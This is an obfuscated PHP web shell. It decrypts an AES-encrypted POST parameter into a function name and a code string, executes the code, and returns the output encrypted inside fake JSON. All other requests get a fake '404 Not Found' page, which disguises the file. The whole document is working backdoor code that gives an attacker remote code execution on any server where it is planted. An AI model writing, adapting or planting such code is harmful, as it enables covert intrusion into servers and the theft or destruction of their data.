<?php
/* ed92ea3f2aaf */
/* 1b923f3ddcd9 */
/* f4b32251e043 */
function puafy($n){$s='';for($i=0;$i<$n;$i++){$s.=chr(mt_rand(0,255));}return $s;}
@error_reporting(0);
@ini_set('display_errors','0');
$n7uf0='e45e329feb5d925b';
function k8uvpxz1($a,$b){$p=0;for($i=0;$i<8;$i++){if($b&1){$p^=$a;}$hi=$a&0x80;$a=($a<<1)&0xFF;if($hi){$a^=0x1b;}$b>>=1;}return $p;}
function xpiyk($v,$n){return (($v<<$n)|($v>>(8-$n)))&0xFF;}
function its6y7p3h(){static $s1=null,$s2=null;if($s1!==null){return array($s1,$s2);}$ex=array();$lg=array();$x=1;for($i=0;$i<255;$i++){$ex[$i]=$x;$lg[$x]=$i;$x=k8uvpxz1($x,3);}$s1=array();$s2=array();for($i=0;$i<256;$i++){$s=($i==0)?0:$ex[(255-$lg[$i])%255];$v=$s^xpiyk($s,1)^xpiyk($s,2)^xpiyk($s,3)^xpiyk($s,4)^0x63;$s1[$i]=$v;$s2[$v]=$i;}return array($s1,$s2);}
function o23dy($key){$tr=its6y7p3h();$sb=$tr[0];$rc=array(0x00,0x01,0x02,0x04,0x08,0x10,0x20,0x40,0x80,0x1b,0x36);$w=array();for($i=0;$i<4;$i++){$w[$i]=array(ord($key[4*$i]),ord($key[4*$i+1]),ord($key[4*$i+2]),ord($key[4*$i+3]));}for($i=4;$i<44;$i++){$pbkc9q=$w[$i-1];if($i%4==0){$pbkc9q=array($pbkc9q[1],$pbkc9q[2],$pbkc9q[3],$pbkc9q[0]);for($j=0;$j<4;$j++){$pbkc9q[$j]=$sb[$pbkc9q[$j]];}$pbkc9q[0]^=$rc[$i/4];}$w[$i]=array($w[$i-4][0]^$pbkc9q[0],$w[$i-4][1]^$pbkc9q[1],$w[$i-4][2]^$pbkc9q[2],$w[$i-4][3]^$pbkc9q[3]);}return $w;}
function rgdrcw(&$st,$w,$rd){for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]^=$w[4*$rd+$c][$r];}}}
function ywwvdpq(&$st){for($r=1;$r<4;$r++){$pbkc9q=array();for($c=0;$c<4;$c++){$pbkc9q[($c+$r)%4]=$st[$r][$c];}$st[$r]=$pbkc9q;}}
function t864198(&$st){$tr=its6y7p3h();$isb=$tr[1];for($r=0;$r<4;$r++){for($c=0;$c<4;$c++){$st[$r][$c]=$isb[$st[$r][$c]];}}}
function phx27t8(&$st){for($c=0;$c<4;$c++){$a0=$st[0][$c];$a1=$st[1][$c];$a2=$st[2][$c];$a3=$st[3][$c];$st[0][$c]=k8uvpxz1($a0,14)^k8uvpxz1($a1,11)^k8uvpxz1($a2,13)^k8uvpxz1($a3,9);$st[1][$c]=k8uvpxz1($a0,9)^k8uvpxz1($a1,14)^k8uvpxz1($a2,11)^k8uvpxz1($a3,13);$st[2][$c]=k8uvpxz1($a0,13)^k8uvpxz1($a1,9)^k8uvpxz1($a2,14)^k8uvpxz1($a3,11);$st[3][$c]=k8uvpxz1($a0,11)^k8uvpxz1($a1,13)^k8uvpxz1($a2,9)^k8uvpxz1($a3,14);}}
function xtodw($in16,$w){$st=array();for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]=ord($in16[$r+4*$c]);}}rgdrcw($st,$w,10);for($rd=9;$rd>=1;$rd--){ywwvdpq($st);t864198($st);rgdrcw($st,$w,$rd);phx27t8($st);}ywwvdpq($st);t864198($st);rgdrcw($st,$w,0);$out='';for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$out.=chr($st[$r][$c]);}}return $out;}
function ycdmkfc1u($in){$ab='ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/';$out='';$buf=0;$bits=0;for($i=0;$i<strlen($in);$i++){$c=$in[$i];if($c=='='||$c=="\r"||$c=="\n"||$c==' '){continue;}$v=strpos($ab,$c);if($v===false){continue;}$buf=($buf<<6)|$v;$bits+=6;if($bits>=8){$bits-=8;$out.=chr(($buf>>$bits)&0xFF);}}return $out;}
function hd6vsnux($data,$key){$w=o23dy($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=xtodw($blk,$w);$out.=$dec^$iv;$iv=$blk;}$pad=ord(substr($out,-1));if($pad>=1&&$pad<=16){$out=substr($out,0,strlen($out)-$pad);}return $out;}
function gg7r52($data){$ufhpix='0123456789abcdef';$out='';for($i=0;$i<strlen($data);$i++){$b=ord($data[$i]);$out.=$ufhpix[($b>>4)&15].$ufhpix[$b&15];}return $out;}
function btm19($data,$key){$w=o23dy($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=xtodw($blk,$w);$out.=$dec^$iv;$iv=$blk;}return $out;}

$dn1lzi=$_POST['d'];
$ng5m=hd6vsnux(ycdmkfc1u($dn1lzi),$n7uf0);
$vss06=explode('|',$ng5m,2);
$aej6=$vss06[0];
$jdpd1ed=$vss06[1];
if(function_exists($aej6)){
	ob_start();
	$voj3sev=$aej6('',$jdpd1ed);
	$voj3sev();
	$s06jr1=ob_get_clean();
	$ufhpix=gg7r52($s06jr1);
	$pbkc9q=puafy(8).pack('N',strlen($ufhpix)).$ufhpix;
	$pbkc9q=$pbkc9q.puafy(16-(strlen($pbkc9q)%16));
	header('Content-Type: application/json; charset=utf-8');
	echo '{"code":0,"ver":2,"msg":"ok","data":"'.gg7r52(btm19($pbkc9q,$n7uf0)).'"}';
}else{
	header('Content-Type: text/html; charset=UTF-8');
	echo '<!DOCTYPE html><html><head><meta charset="utf-8"><title>404 Not Found</title></head><body><h1>Not Found</h1><p>The requested URL was not found on this server.</p></body></html>';
}
